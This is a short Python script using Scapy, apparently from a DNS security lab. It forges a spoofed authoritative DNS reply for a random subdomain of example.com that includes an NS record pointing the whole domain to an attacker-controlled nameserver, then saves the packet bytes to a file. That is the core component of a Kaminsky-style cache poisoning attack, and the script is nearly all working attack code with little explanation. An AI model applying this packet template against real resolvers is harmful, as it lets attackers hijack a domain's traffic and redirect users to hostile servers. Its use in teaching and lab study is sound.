# Create Spoofed DNS packet using Scapy (Save it to a file)

#!/usr/bin/python3
from scapy.all import *

targetName = "aaaaa.example.com"
targetDomain = "example.com"
attackerNS = "ns.attacker32.com"

dstIP = "10.0.2.7"
srcIP = "1.2.3.4"

# Construct the IP and UDP header
ip = IP(dst=dstIP, src=srcIP)
udp = UDP(dport=33333, sport=53, chksum=0)

# Construct the DNS header and records
Qdsec = DNSQR(qname=targetName)  # Question
Anssec = DNSRR(rrname=targetName, type="A", rdata="1.1.1.1", ttl=259200)  # Answer
NSsec = DNSRR(rrname=targetDomain, type="NS", rdata=attackerNS, ttl=259200)  # NS record
dns = DNS(
    id=0xAAAA,
    aa=1,
    rd=1,
    qr=1,
    qdcount=1,
    ancount=1,
    nscount=1,
    arcount=0,
    qd=Qdsec,
    an=Anssec,
    ns=NSsec,
)

Replypkt = ip / udp / dns
with open("ip_resp.bin", "wb") as f:  # Saving to file
    f.write(bytes(Replypkt))
